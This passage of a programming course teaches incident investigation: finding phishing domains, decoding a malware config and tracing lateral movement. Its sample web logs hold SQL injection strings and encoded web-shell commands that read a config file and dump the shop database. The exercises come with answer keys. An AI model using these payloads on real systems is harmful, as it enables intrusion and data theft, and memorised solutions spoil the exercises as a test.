@@@ level iv-01
title: The email
lang: any
act: 1
carry: evidence/domains.txt
finding: The email used two domains that do not belong to the company.
concepts: phishing, domains, regex
read: python-regex, bash-grep, ps-regex, malware-iocs

## brief

**Thursday, 10:30.** Priya in finance opened an "overdue invoice" this morning. Now her computer is slow. She has forwarded you the email.

The company's domain is `meridian.example`. Subdomains such as `www.meridian.example` are fine too.

Read `mail.txt` and print every **other** domain in it. A domain is whatever follows `@`, `http://` or `https://`. Print them in lower case, sorted, with no repeats.

What you print is saved as `evidence/domains.txt` for the next step.

## files

```file mail.txt
From: "Meridian Accounts" <accounts@meridian.example>
Reply-To: billing@meridian-invoices.example
To: priya@meridian.example
Subject: Overdue invoice 4471

Hello Priya,

Your invoice is overdue. View it here:
https://portal.meridian.example.files-share.example/view/4471

Our website: https://www.meridian.example/help
Questions? Write to Billing@Meridian-Invoices.example today
```

```file mail.txt case=lookalike
From: it@notmeridian.example
To: sam@meridian.example

Reset your password: HTTP://Login.Example/reset
or use https://meridian.example/reset instead
```

```file mail.txt case=many
From: news@updates.meridian.example
Reply-To: a@one.example
Cc: b@two.example, a@one.example

See http://three.example/x and https://meridian.example.org/y
```

## starter

```python starter
import re

with open("mail.txt") as f:
    text = f.read()

# Find the domains, then leave out the company's own.
```

```bash starter
#!/bin/bash
# Find the domains in mail.txt, then leave out the company's own.
```

```powershell starter
$text = Get-Content mail.txt -Raw

# Find the domains, then leave out the company's own.
```

## solution

```python solution
import re

with open("mail.txt") as f:
    text = f.read().lower()

domains = set(re.findall(r"(?:https?://|@)([a-z0-9.-]+)", text))
for domain in sorted(domains):
    if domain != "meridian.example" and not domain.endswith(".meridian.example"):
        print(domain)
```

```bash solution
#!/bin/bash
tr 'A-Z' 'a-z' < mail.txt |
  grep -oE '(https?://|@)[a-z0-9.-]+' |
  sed -E 's#^(https?://|@)##' |
  grep -vE '(^|\.)meridian\.example$' |
  sort -u
```

```powershell solution
$text = (Get-Content mail.txt -Raw).ToLower()

[regex]::Matches($text, '(?:https?://|@)([a-z0-9.-]+)') |
    ForEach-Object { $_.Groups[1].Value } |
    Where-Object { $_ -notmatch '(^|\.)meridian\.example$' } |
    Sort-Object -Unique
```

## hints

- One pattern can find all three kinds: `(https?://|@)` followed by letters, digits, dots and dashes.
- Read a domain from the right. `portal.meridian.example.files-share.example` belongs to `files-share.example`, whatever it starts with.
- Keep a domain unless it is exactly `meridian.example` or **ends** with `.meridian.example`. The dot matters.

## debrief

The `From` address was forged, but `Reply-To` and the link had to be real for the trick to work. Those are the parts to search for.

## check

- case main: Priya's email
- case lookalike: a domain that only looks like ours, and capitals
- case many: several domains

@@@ level iv-02
title: Who clicked?
lang: any
act: 1
carry: evidence/computers.txt
finding: Three people reached the fake site. Priya was the first.
concepts: joining data, CSV, first match
read: python-csv, bash-awk, ps-csv

## brief

**10:45.** Phishing emails rarely go to one person. The web proxy keeps a record of every site visited.

Using `evidence/domains.txt`, find every computer in `proxy.csv` that reached one of those domains. Ignore requests that were `blocked`.

Print the **first** visit from each computer as `time computer user`. The log is already in time order.

## files

```file proxy.csv
time,user,computer,host,action
09:02,tom,PC-120,www.meridian.example,allowed
09:14,priya,PC-114,portal.meridian.example.files-share.example,allowed
09:15,priya,PC-114,portal.meridian.example.files-share.example,allowed
09:22,lena,PC-142,portal.meridian.example,allowed
09:31,sam,PC-131,portal.meridian.example.files-share.example,allowed
09:40,lena,PC-142,portal.meridian.example.files-share.example,blocked
10:05,omar,PC-150,meridian-invoices.example,allowed
10:07,sam,PC-131,meridian-invoices.example,allowed
```

```file evidence/domains.txt case=blocked
one.example
two.example
```

```file proxy.csv case=blocked
time,user,computer,host,action
08:01,ana,PC-201,one.example,blocked
08:09,ben,PC-202,two.example,allowed
08:15,ana,PC-201,two.example,allowed
08:20,ben,PC-202,one.example,allowed
08:30,cat,PC-203,not-one.example,allowed
```

## starter

```python starter
import csv

with open("evidence/domains.txt") as f:
    domains = set(f.read().split())

with open("proxy.csv") as f:
    for row in csv.DictReader(f):
        pass  # row["host"], row["action"], row["computer"] ...
```

```bash starter
#!/bin/bash
# proxy.csv has the columns time,user,computer,host,action
```

```powershell starter
$domains = Get-Content evidence/domains.txt

foreach ($row in Import-Csv proxy.csv) {
    # $row.host, $row.action, $row.computer ...
}
```

## solution

```python solution
import csv

with open("evidence/domains.txt") as f:
    domains = set(f.read().split())

seen = set()
with open("proxy.csv") as f:
    for row in csv.DictReader(f):
        if row["host"] not in domains or row["action"] != "allowed":
            continue
        if row["computer"] not in seen:
            seen.add(row["computer"])
            print(row["time"], row["computer"], row["user"])
```

```bash solution
#!/bin/bash
declare -A bad seen
while read -r domain; do
  bad[$domain]=1
done < evidence/domains.txt

while IFS=, read -r time user computer host action; do
  [[ -n ${bad[$host]} && $action == allowed ]] || continue
  [[ -n ${seen[$computer]} ]] && continue
  seen[$computer]=1
  echo "$time $computer $user"
done < proxy.csv
```

```powershell solution
$domains = Get-Content evidence/domains.txt
$seen = @{}

foreach ($row in Import-Csv proxy.csv) {
    if ($domains -notcontains $row.host -or $row.action -ne "allowed") { continue }
    if (-not $seen.ContainsKey($row.computer)) {
        $seen[$row.computer] = $true
        "$($row.time) $($row.computer) $($row.user)"
    }
}
```

## hints

- Load the domains first, then go through the log once and compare the whole host name.
- Keep a set of computers you have already printed.
- Check `allowed` **before** you mark a computer as seen. A blocked visit should not hide a later one.

## debrief

Three visits, not one. Lena's request was blocked, so she only needs a warning. Knowing how far something spread is called scoping, and it decides everything you do next.

## check

- case main: this morning's proxy log
- case blocked: a blocked visit before a real one

@@@ level iv-03
title: The attachment
lang: any
act: 1
carry: evidence/config.txt
finding: The attachment hides a server address, a port, a file name and a scheduled task.
concepts: decoding, Base64, sorting numbers
read: python-encoding, bash-encoding, ps-encoding, malware-safety

## brief

**11:20.** The fake site handed out a file. A colleague has saved a harmless text copy as `invoice.txt`.

Its real settings are cut into pieces named `p1`, `p2` and so on, in the wrong order. Put the pieces in **number** order, join them, decode the Base64 and print the result.

Ignore every other line. As always: read it, never run it.

## files

```file invoice.txt
' harmless training copy: it does nothing
p1 = "c2VydmVyP"
p10 = "GVjaw=="
p8 = "KdGFzaz1V"
title = "Invoice 4471"
p6 = "GU9dXBkLX"
p4 = "KcG9ydD04"
p2 = "TE5OC41MS"
spare = "bm90IHRoaXMgb25l"
p9 = "cGRhdGVDa"
p7 = "N2Yy5leGU"
p5 = "NDQzCmZpb"
p3 = "4xMDAuMjM"
```

```file invoice.txt case=other
' harmless training copy: it does nothing
p1 = "c2Vyd"
p8 = "wMDEK"
xp1 = "bm8="
p15 = "Rlc1N"
p6 = "Apwb3"
p13 = "dGFza"
p4 = "wLjEx"
p11 = "Rlcy5"
p2 = "mVyPT"
p9 = "ZmlsZ"
p16 = "5bmM="
p7 = "J0PTk"
p14 = "z1Ob3"
p5 = "My44M"
p12 = "leGUK"
p3 = "IwMy4"
p10 = "T1ub3"
```

## starter

```python starter
import base64
import re

with open("invoice.txt") as f:
    text = f.read()

# Each piece looks like:  p3 = "abcd"
```

```bash starter
#!/bin/bash
# Each piece in invoice.txt looks like:  p3 = "abcd"
```

```powershell starter
$lines = Get-Content invoice.txt

# Each piece looks like:  p3 = "abcd"
```

## solution

```python solution
import base64
import re

with open("invoice.txt") as f:
    text = f.read()

pieces = re.findall(r'^p(\d+) = "([^"]*)"$', text, re.MULTILINE)
pieces.sort(key=lambda piece: int(piece[0]))
joined = "".join(value for number, value in pieces)
print(base64.b64decode(joined).decode())
```

```bash solution
#!/bin/bash
sed -nE 's/^p([0-9]+) = "([^"]*)"$/\1 \2/p' invoice.txt |
  sort -n |
  awk '{ printf "%s", $2 }' |
  base64 -d
```

```powershell solution
$pieces = foreach ($line in Get-Content invoice.txt) {
    if ($line -match '^p(\d+) = "([^"]*)"$') {
        [pscustomobject]@{ Number = [int]$Matches[1]; Value = $Matches[2] }
    }
}

$joined = ($pieces | Sort-Object Number | ForEach-Object { $_.Value }) -join ""
[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($joined))
```

## hints

- Pick out the number and the text of each piece with one pattern.
- If the result is nonsense, check the order. Sorted as text, `p10` comes before `p2`.
- Join all the pieces **before** decoding. One piece alone may not be valid Base64.

## debrief

Cutting text into pieces defeats a simple search, and nothing else. You now have four new things to look for, and nobody had to run the file.

## check

- case main: the attachment from the fake site
- case other: another file made the same way

@@@ level iv-04
title: Calling home
lang: any
act: 1
carry: evidence/infected.txt
finding: Two of the three computers are infected, and so is the file server.
concepts: grouping, totals, joining data
read: python-collections, bash-awk, ps-pipeline

## brief

**11:50.** Visiting the site is not the same as running the file. An infected machine will have contacted the server in `evidence/config.txt`.

Go through `firewall.csv` and find the connections to that `server` **and** `port`. Use `hosts.csv` to turn addresses into names.

For each computer, print its name, the number of connections and the total bytes. Add `known` if it is in `evidence/computers.txt`, or `new` if it is not. Sort by name:

```text
PC-001 2 800 known
```

## files

```file hosts.csv
address,computer
10.0.4.14,PC-114
10.0.4.31,PC-131
10.0.4.42,PC-142
10.0.4.50,PC-150
10.0.9.5,SRV-FILES
```

```file firewall.csv
time,source,destination,port,bytes
09:16,10.0.4.14,198.51.100.23,8443,420
09:33,10.0.4.31,198.51.100.23,8443,420
10:05,10.0.4.50,198.51.100.23,443,1310
10:16,10.0.4.14,198.51.100.23,8443,420
10:20,10.0.4.42,198.51.100.230,8443,900
10:33,10.0.4.31,198.51.100.23,8443,7150
11:04,10.0.9.5,198.51.100.23,8443,420
11:16,10.0.4.14,198.51.100.23,8443,420
11:31,10.0.9.5,198.51.100.23,8443,48200000
```

```file evidence/config.txt case=second
server=203.0.113.80
port=9001
file=notes.exe
task=NotesSync
```

```file evidence/computers.txt case=second
08:09 PC-202 ben
```

```file hosts.csv case=second
address,computer
10.0.4.20,PC-120
10.0.4.2,PC-202
10.0.9.9,SRV-MAIL
```

```file firewall.csv case=second
time,source,destination,port,bytes
08:11,10.0.9.9,203.0.113.80,9001,100
08:12,10.0.4.2,203.0.113.80,9001,50
08:13,10.0.4.20,203.0.113.80,9001,60
08:14,10.0.4.2,203.0.113.80,900,5000
08:15,10.0.4.2,203.0.113.80,9001,25
```

## starter

```python starter
import csv

config = {}
with open("evidence/config.txt") as f:
    for line in f:
        name, value = line.strip().split("=", 1)
        config[name] = value

# Next: hosts.csv, evidence/computers.txt and firewall.csv
```

```bash starter
#!/bin/bash
server=$(sed -n 's/^server=//p' evidence/config.txt)
port=$(sed -n 's/^port=//p' evidence/config.txt)

# Next: hosts.csv, evidence/computers.txt and firewall.csv
```

```powershell starter
$config = @{}
foreach ($line in Get-Content evidence/config.txt) {
    $name, $value = $line -split "=", 2
    $config[$name] = $value
}

# Next: hosts.csv, evidence/computers.txt and firewall.csv
```

## solution

```python solution
import csv

config = {}
with open("evidence/config.txt") as f:
    for line in f:
        name, value = line.strip().split("=", 1)
        config[name] = value

with open("hosts.csv") as f:
    names = {row["address"]: row["computer"] for row in csv.DictReader(f)}

with open("evidence/computers.txt") as f:
    known = {line.split()[1] for line in f}

totals = {}
with open("firewall.csv") as f:
    for row in csv.DictReader(f):
        if row["destination"] == config["server"] and row["port"] == config["port"]:
            count, size = totals.get(names[row["source"]], (0, 0))
            totals[names[row["source"]]] = (count + 1, size + int(row["bytes"]))

for computer in sorted(totals):
    count, size = totals[computer]
    print(computer, count, size, "known" if computer in known else "new")
```

```bash solution
#!/bin/bash
server=$(sed -n 's/^server=//p' evidence/config.txt)
port=$(sed -n 's/^port=//p' evidence/config.txt)

declare -A name known count size
while IFS=, read -r address computer; do
  name[$address]=$computer
done < hosts.csv

while read -r _ computer _; do
  known[$computer]=1
done < evidence/computers.txt

while IFS=, read -r _ source destination to bytes; do
  [[ $destination == "$server" && $to == "$port" ]] || continue
  computer=${name[$source]}
  count[$computer]=$((${count[$computer]:-0} + 1))
  size[$computer]=$((${size[$computer]:-0} + bytes))
done < firewall.csv

for computer in "${!count[@]}"; do
  status=new
  [[ -n ${known[$computer]} ]] && status=known
  echo "$computer ${count[$computer]} ${size[$computer]} $status"
done | sort
```

```powershell solution
$config = @{}
foreach ($line in Get-Content evidence/config.txt) {
    $name, $value = $line -split "=", 2
    $config[$name] = $value
}

$names = @{}
foreach ($row in Import-Csv hosts.csv) { $names[$row.address] = $row.computer }

$known = Get-Content evidence/computers.txt | ForEach-Object { ($_ -split " ")[1] }

$count = @{}
$size = @{}
foreach ($row in Import-Csv firewall.csv) {
    if ($row.destination -ne $config["server"] -or $row.port -ne $config["port"]) { continue }
    $computer = $names[$row.source]
    $count[$computer] += 1
    $size[$computer] += [int]$row.bytes
}

foreach ($computer in $count.Keys | Sort-Object) {
    $status = if ($known -contains $computer) { "known" } else { "new" }
    "$computer $($count[$computer]) $($size[$computer]) $status"
}
```

## hints

- Build three lookups first: the settings, address to name, and the set of known computers.
- Then go through the firewall log once, adding to a count and a total for each name.
- Compare the whole address and the whole port. `198.51.100.230` is a different machine, and port 443 is a different service.

## debrief

Omar visited the site but never ran the file, so PC-150 can be cleared. The surprise is `SRV-FILES`. Nobody reads email on a file server, so the attacker moved there from somewhere else, and it has sent out 48 MB.

## check

- case main: this morning's firewall log
- case second: another network

@@@ level iv-05
title: Sideways
lang: any
act: 1
carry: evidence/movement.txt
finding: The attacker guessed the password of svc-print from Sam's computer and used it on the file server.
concepts: lateral movement, order of events
read: windows-events, python-csv, bash-loops, ps-csv

## brief

**12:15.** Something let the attacker onto a server. Moving from one machine to another is called **lateral movement**, and it leaves logons behind.

Take each `new` computer in `evidence/infected.txt`, in file order. In `logons.csv`, which is in time order, find the **first** `ok` logon to it from **another infected computer**. Print:

```text
target time account source failures
```

`failures` is how many `fail` logons came earlier from the same source to the same target, with any account.

## files

```file logons.csv
time,account,source,target,result
09:05,tom,PC-120,SRV-FILES,fail
09:06,tom,PC-120,SRV-FILES,ok
10:35,sam,PC-131,SRV-MAIL,ok
10:52,administrator,PC-131,SRV-FILES,fail
10:52,backup,PC-131,SRV-FILES,fail
10:53,svc-print,PC-131,SRV-FILES,fail
10:53,svc-print,PC-131,SRV-FILES,fail
10:55,lena,PC-142,SRV-FILES,ok
11:02,svc-print,PC-131,SRV-FILES,ok
11:09,svc-print,PC-131,SRV-FILES,fail
11:12,svc-print,PC-131,SRV-FILES,ok
```

```file evidence/infected.txt case=chain
PC-202 2 75 known
SRV-MAIL 1 100 new
SRV-WEB 4 900 new
```

```file logons.csv case=chain
time,account,source,target,result
08:20,ben,PC-202,SRV-WEB,fail
08:21,ben,PC-202,SRV-WEB,fail
08:22,ben,PC-202,SRV-MAIL,ok
08:30,ana,PC-201,SRV-WEB,ok
08:40,root,SRV-MAIL,SRV-WEB,fail
08:41,deploy,SRV-MAIL,SRV-WEB,ok
```

## starter

```python starter
import csv

with open("evidence/infected.txt") as f:
    infected = [line.split() for line in f]

with open("logons.csv") as f:
    logons = list(csv.DictReader(f))
```

```bash starter
#!/bin/bash
# evidence/infected.txt: computer connections bytes status
# logons.csv: time,account,source,target,result
```

```powershell starter
$infected = Get-Content evidence/infected.txt
$logons = Import-Csv logons.csv
```

## solution

```python solution
import csv

with open("evidence/infected.txt") as f:
    infected = [line.split() for line in f]
names = {row[0] for row in infected}

with open("logons.csv") as f:
    logons = list(csv.DictReader(f))

for target, _, _, status in infected:
    if status != "new":
        continue
    failures = {}
    for row in logons:
        source = row["source"]
        if row["target"] != target or source == target or source not in names:
            continue
        if row["result"] == "ok":
            print(target, row["time"], row["account"], source, failures.get(source, 0))
            break
        failures[source] = failures.get(source, 0) + 1
```

```bash solution
#!/bin/bash
declare -A infected
while read -r computer _; do
  infected[$computer]=1
done < evidence/infected.txt

while read -r target _ _ status; do
  [[ $status == new ]] || continue
  declare -A failures=()
  while IFS=, read -r time account source to result; do
    [[ $to == "$target" && $source != "$target" && -n ${infected[$source]} ]] || continue
    if [[ $result == ok ]]; then
      echo "$target $time $account $source ${failures[$source]:-0}"
      break
    fi
    failures[$source]=$((${failures[$source]:-0} + 1))
  done < logons.csv
done < evidence/infected.txt
```

```powershell solution
$infected = Get-Content evidence/infected.txt
$names = $infected | ForEach-Object { ($_ -split " ")[0] }
$logons = Import-Csv logons.csv

foreach ($line in $infected) {
    $target, $null, $null, $status = $line -split " "
    if ($status -ne "new") { continue }

    $failures = @{}
    foreach ($row in $logons) {
        if ($row.target -ne $target -or $row.source -eq $target -or $names -notcontains $row.source) { continue }
        if ($row.result -eq "ok") {
            "$target $($row.time) $($row.account) $($row.source) $([int]$failures[$row.source])"
            break
        }
        $failures[$row.source] += 1
    }
}
```

## hints

- Two loops: the outer one over the `new` computers, the inner one over the logons.
- Skip rows for other targets, and rows from computers that are not infected.
- Count failures for each source as you go. At the first `ok`, print and stop the inner loop.

## debrief

Four failures and then a success: the attacker guessed the password of a service account. `svc-print` runs printers, so it had no reason to log on from Sam's desk. Service accounts deserve long random passwords and tight limits on where they can log on.

## check

- case main: this morning's logons
- case chain: two servers, one reached through the other

@@@ level iv-06
title: The report
lang: any
act: 1
difficulty: boss
finding: Case closed.
concepts: everything from the case
read: malware-iocs, windows-accounts, python-strings, bash-strings, ps-strings

## brief

**13:00.** The board wants facts and the IT team wants a list of things to do. Pull it all together from your evidence, plus `files.csv` from the file server.

Print these lines, in this order:

1. `started: time user on computer`: the first line of `computers.txt` whose computer is in `infected.txt`
2. `block: domain` for each domain, then `block: server` from the settings. Write every `.` as `[.]`.
3. `isolate: computer` for each infected computer
4. `reset: account` for the user of each infected computer, and each account in `movement.txt`. Sorted, no repeats.
5. `stolen: N files, B bytes`: the rows of `files.csv` where the account and server match a line in `movement.txt`, at or after its time

Keep the order of the evidence files, except in step 4.

## files

```file files.csv
time,account,server,path,bytes
09:07,tom,SRV-FILES,plans/roof.pdf,310000
10:50,svc-print,SRV-FILES,queue/job-1.txt,900
10:58,lena,SRV-FILES,hr/rota.xlsx,41000
11:02,svc-print,SRV-FILES,finance/payroll.xlsx,18200000
11:10,svc-print,SRV-FILES,finance/suppliers.csv,9400000
11:14,svc-print,SRV-MAIL,queue/job-2.txt,700
11:22,svc-print,SRV-FILES,finance/bank-details.xlsx,20600000
```

```file evidence/domains.txt case=second
one.example
```

```file evidence/computers.txt case=second
08:05 PC-201 ana
08:09 PC-202 ben
08:30 PC-203 cat
```

```file evidence/config.txt case=second
server=203.0.113.80
port=9001
file=notes.exe
task=NotesSync
```

```file evidence/infected.txt case=second
PC-202 2 75 known
PC-203 1 25 known
SRV-MAIL 1 100 new
SRV-WEB 4 900 new
```

```file evidence/movement.txt case=second
SRV-MAIL 08:22 ben PC-202 0
SRV-WEB 08:41 deploy SRV-MAIL 1
```

```file files.csv case=second
time,account,server,path,bytes
08:21,ben,SRV-MAIL,a.txt,1
08:22,ben,SRV-MAIL,b.txt,10
08:50,ben,SRV-WEB,c.txt,100
08:51,deploy,SRV-WEB,d.txt,1000
09:00,deploy,SRV-MAIL,e.txt,10000
```

## starter

```python starter
import csv


def rows(path):
    with open(path) as f:
        return [line.split() for line in f]


domains = rows("evidence/domains.txt")
computers = rows("evidence/computers.txt")   # time computer user
infected = rows("evidence/infected.txt")     # computer connections bytes status
movement = rows("evidence/movement.txt")     # target time account source failures
```

```bash starter
#!/bin/bash
# evidence/domains.txt     one domain on each line
# evidence/computers.txt   time computer user
# evidence/config.txt      server=... and more
# evidence/infected.txt    computer connections bytes status
# evidence/movement.txt    target time account source failures
```

```powershell starter
$domains = Get-Content evidence/domains.txt
$computers = Get-Content evidence/computers.txt   # time computer user
$infected = Get-Content evidence/infected.txt     # computer connections bytes status
$movement = Get-Content evidence/movement.txt     # target time account source failures
```

## solution

```python solution
import csv


def rows(path):
    with open(path) as f:
        return [line.split() for line in f]


domains = rows("evidence/domains.txt")
computers = rows("evidence/computers.txt")
infected = [row[0] for row in rows("evidence/infected.txt")]
movement = rows("evidence/movement.txt")

with open("evidence/config.txt") as f:
    config = dict(line.strip().split("=", 1) for line in f)

victims = [row for row in computers if row[1] in infected]
time, computer, user = victims[0]
print(f"started: {time} {user} on {computer}")

for address in [row[0] for row in domains] + [config["server"]]:
    print("block:", address.replace(".", "[.]"))

for computer in infected:
    print("isolate:", computer)

accounts = {row[2] for row in victims} | {row[2] for row in movement}
for account in sorted(accounts):
    print("reset:", account)

count = size = 0
with open("files.csv") as f:
    for row in csv.DictReader(f):
        for target, since, account, _, _ in movement:
            if row["server"] == target and row["account"] == account and row["time"] >= since:
                count += 1
                size += int(row["bytes"])
print(f"stolen: {count} files, {size} bytes")
```

```bash solution
#!/bin/bash
declare -A infected
while read -r computer _; do
  infected[$computer]=1
done < evidence/infected.txt

accounts=()
started=""
while read -r time computer user; do
  [[ -n ${infected[$computer]} ]] || continue
  [[ -z $started ]] && started="$time $user on $computer"
  accounts+=("$user")
done < evidence/computers.txt
echo "started: $started"

server=$(sed -n 's/^server=//p' evidence/config.txt)
while read -r address; do
  echo "block: ${address//./[.]}"
done < <(cat evidence/domains.txt; echo "$server")

while read -r computer _; do
  echo "isolate: $computer"
done < evidence/infected.txt

while read -r _ _ account _; do
  accounts+=("$account")
done < evidence/movement.txt
printf 'reset: %s\n' "${accounts[@]}" | sort -u

count=0
size=0
while IFS=, read -r time account server _ bytes; do
  while read -r target since user _; do
    if [[ $server == "$target" && $account == "$user" && ! $time < $since ]]; then
      count=$((count + 1))
      size=$((size + bytes))
    fi
  done < evidence/movement.txt
done < files.csv
echo "stolen: $count files, $size bytes"
```

```powershell solution
$domains = Get-Content evidence/domains.txt
$infected = Get-Content evidence/infected.txt | ForEach-Object { ($_ -split " ")[0] }

$victims = foreach ($line in Get-Content evidence/computers.txt) {
    $time, $computer, $user = $line -split " "
    if ($infected -contains $computer) {
        [pscustomobject]@{ Time = $time; Computer = $computer; User = $user }
    }
}
$movement = foreach ($line in Get-Content evidence/movement.txt) {
    $target, $since, $account, $null = $line -split " "
    [pscustomobject]@{ Target = $target; Since = $since; Account = $account }
}
$first = @($victims)[0]
"started: $($first.Time) $($first.User) on $($first.Computer)"

$server = (Get-Content evidence/config.txt | Where-Object { $_ -like "server=*" }) -replace "^server=", ""
@($domains) + $server | ForEach-Object { "block: " + $_.Replace(".", "[.]") }

$infected | ForEach-Object { "isolate: $_" }

@($victims.User) + @($movement.Account) | Sort-Object -Unique | ForEach-Object { "reset: $_" }

$count = 0
$size = 0
foreach ($row in Import-Csv files.csv) {
    foreach ($move in $movement) {
        if ($row.server -eq $move.Target -and $row.account -eq $move.Account -and $row.time -ge $move.Since) {
            $count++
            $size += [int]$row.bytes
        }
    }
}
"stolen: $count files, $size bytes"
```

## hints

- Do one numbered line at a time and press Run after each. The first difference shows you where to go next.
- Load the infected computers once. Lines 1, 3 and 4 all need them.
- Times written as `09:14` sort correctly as text, so you can compare them directly.
- For line 5, all three must match one line of `movement.txt`: the server, the account, and a time that is not earlier.

## debrief

From one email to three stolen finance files in two hours, and you can prove each step. Now look back for the cheapest place to have stopped it: a warning on outside email, a stronger password on `svc-print`, or a firewall that asks why a file server needs the internet.

## check

- case main: the whole morning
- case second: another investigation

@@@ level iv-07
title: Noise in the log
lang: any
act: 2
carry: evidence/scanners.txt
finding: Two addresses asked for lots of pages that do not exist.
concepts: web logs, sets, counting
read: python-collections, bash-awk, ps-collections

## brief

**Monday, 11:00.** A small online bookshop calls. Customers are getting spam at addresses they only ever gave to the shop. All you have is this morning's web log.

Each line of `access.log` is `address time method path status bytes`.

Attackers often start by guessing at pages, and wrong guesses get status `404`. Find every address that got a 404 for **at least 5 different paths**. Print the address and how many different paths, highest first. Break ties by address.

## files

```file access.log
192.0.2.40 09:05:11 GET / 200 5120
192.0.2.40 09:05:20 GET /book.php?id=7 200 2048
192.0.2.60 09:08:02 GET /img/old-logo.png 404 0
198.51.100.77 09:12:01 GET /admin.php 404 0
198.51.100.77 09:12:02 GET /backup.zip 404 0
198.51.100.77 09:12:03 GET /.env 404 0
198.51.100.77 09:12:04 GET /phpmyadmin/ 404 0
198.51.100.77 09:12:05 GET /admin.php 404 0
198.51.100.77 09:12:06 GET /old/ 404 0
198.51.100.77 09:12:07 GET /.git/config 404 0
198.51.100.77 09:12:08 GET /test/ 404 0
192.0.2.60 09:13:01 GET /img/old-logo.png 404 0
192.0.2.15 09:13:05 GET /books/1.html 404 0
192.0.2.60 09:13:11 GET /img/old-logo.png 404 0
192.0.2.15 09:13:15 GET /books/2.html 404 0
192.0.2.60 09:13:21 GET /img/old-logo.png 404 0
192.0.2.15 09:13:25 GET /books/3.html 404 0
192.0.2.60 09:13:31 GET /img/old-logo.png 404 0
192.0.2.15 09:13:35 GET /books/4.html 404 0
192.0.2.60 09:13:41 GET /img/old-logo.png 404 0
192.0.2.15 09:13:45 GET /books/5.html 404 0
192.0.2.15 09:14:30 GET /book.php?id=3 200 2031
198.51.100.77 09:20:31 GET /book.php?id=7%27 500 310
198.51.100.77 09:21:40 GET /book.php?id=7%27+OR+1%3D1 200 48210
198.51.100.77 09:23:05 GET /book.php?id=7%27+UNION+SELECT+name,hash+FROM+staff 200 1930
192.0.2.40 09:24:00 GET /search.php?q=ender%27s+game 200 900
198.51.100.77 09:41:19 POST /login.php 302 0
198.51.100.77 09:46:52 POST /admin/upload.php 200 64
198.51.100.77 09:48:12 GET /uploads/cover-4.gif.php?c=d2hvYW1p 200 46
198.51.100.77 09:48:40 GET /uploads/cover-4.gif.php?c=bHMgL3Zhci93d3cvc2hvcA%3D%3D 200 56
198.51.100.77 09:49:31 GET /uploads/cover-4.gif.php?c=Y2F0IC92YXIvd3d3L3Nob3AvY29uZmlnLnBocA%3D%3D 200 68
192.0.2.40 09:50:00 GET /uploads/cover-2.gif 200 800
198.51.100.77 09:55:08 GET /uploads/cover-4.gif.php?c=bXlzcWxkdW1wIHNob3AgPiB1cGxvYWRzL2Iuc3Fs 200 70
198.51.100.77 09:58:47 GET /uploads/cover-4.gif.php?c=Z3ppcCB1cGxvYWRzL2Iuc3Fs 200 58
198.51.100.77 10:02:33 GET /uploads/b.sql.gz 200 1893400
```

```file access.log case=ties
203.0.113.8 08:00:01 GET /a 404 0
203.0.113.8 08:00:02 GET /b 404 0
203.0.113.8 08:00:03 GET /c 404 0
203.0.113.8 08:00:04 GET /d 404 0
203.0.113.8 08:00:05 GET /e 404 0
203.0.113.5 08:01:01 GET /a 404 0
203.0.113.5 08:01:02 GET /b 404 0
203.0.113.5 08:01:03 GET /c 404 0
203.0.113.5 08:01:04 GET /d 404 0
203.0.113.5 08:01:05 GET /e 404 0
203.0.113.6 08:02:01 GET /a 404 0
203.0.113.6 08:02:02 GET /b 404 0
203.0.113.6 08:02:03 GET /c 404 0
203.0.113.6 08:02:04 GET /d 404 0
203.0.113.6 08:02:05 GET /e 200 404
203.0.113.6 08:02:06 GET /d 404 0
```

## starter

```python starter
with open("access.log") as f:
    for line in f:
        address, time, method, path, status, size = line.split()
```

```bash starter
#!/bin/bash
while read -r address time method path status size; do
  :
done < access.log
```

```powershell starter
foreach ($line in Get-Content access.log) {
    $address, $time, $method, $path, $status, $size = $line -split " "
}
```

## solution

```python solution
missing = {}
with open("access.log") as f:
    for line in f:
        address, time, method, path, status, size = line.split()
        if status == "404":
            missing.setdefault(address, set()).add(path)

for address, paths in sorted(missing.items(), key=lambda item: (-len(item[1]), item[0])):
    if len(paths) >= 5:
        print(address, len(paths))
```

```bash solution
#!/bin/bash
awk '$5 == 404 && !seen[$1, $4]++ { count[$1]++ }
     END { for (a in count) if (count[a] >= 5) print a, count[a] }' access.log |
  sort -k2,2nr -k1,1
```

```powershell solution
$missing = @{}
foreach ($line in Get-Content access.log) {
    $address, $time, $method, $path, $status, $size = $line -split " "
    if ($status -ne "404") { continue }
    if (-not $missing.ContainsKey($address)) { $missing[$address] = @{} }
    $missing[$address][$path] = $true
}

$missing.GetEnumerator() |
    Where-Object { $_.Value.Count -ge 5 } |
    Sort-Object @{ Expression = { $_.Value.Count }; Descending = $true }, Name |
    ForEach-Object { "$($_.Name) $($_.Value.Count)" }
```

## hints

- Keep a set of paths for each address. A set ignores repeats.
- One customer has a broken picture on their page, so they ask for the same missing file again and again. That is one path.
- Test the status column, not the whole line. `404` can also be a size.

## debrief

One of these two is a search engine following old links. A noisy address is a place to start looking, not a verdict.

## check

- case main: this morning's web log
- case ties: a tie, and an address with only four

@@@ level iv-08
title: One quote too many
lang: any
act: 2
carry: evidence/injections.txt
finding: One of the two used SQL injection on the book page, and it worked.
concepts: URL encoding, SQL injection
read: vuln-sql-injection, python-parsing, bash-strings

## brief

**11:20.** The shop's database sits behind `/book.php?id=...`. If that page is badly written, a single quote (`'`) in the address lets a visitor add their own database commands. That is SQL injection.

Addresses in a log are **encoded**: `+` is a space, and `%27` is a quote (27 is its number in hex).

Decode the path of each request. Print `time address path` when:

- the address is in `evidence/scanners.txt`
- the status is `200`
- the decoded path contains a `'`

## files

```file access.log
192.0.2.40 09:05:11 GET / 200 5120
192.0.2.40 09:05:20 GET /book.php?id=7 200 2048
192.0.2.60 09:08:02 GET /img/old-logo.png 404 0
198.51.100.77 09:12:01 GET /admin.php 404 0
198.51.100.77 09:12:02 GET /backup.zip 404 0
198.51.100.77 09:12:03 GET /.env 404 0
198.51.100.77 09:12:04 GET /phpmyadmin/ 404 0
198.51.100.77 09:12:05 GET /admin.php 404 0
198.51.100.77 09:12:06 GET /old/ 404 0
198.51.100.77 09:12:07 GET /.git/config 404 0
198.51.100.77 09:12:08 GET /test/ 404 0
192.0.2.60 09:13:01 GET /img/old-logo.png 404 0
192.0.2.15 09:13:05 GET /books/1.html 404 0
192.0.2.60 09:13:11 GET /img/old-logo.png 404 0
192.0.2.15 09:13:15 GET /books/2.html 404 0
192.0.2.60 09:13:21 GET /img/old-logo.png 404 0
192.0.2.15 09:13:25 GET /books/3.html 404 0
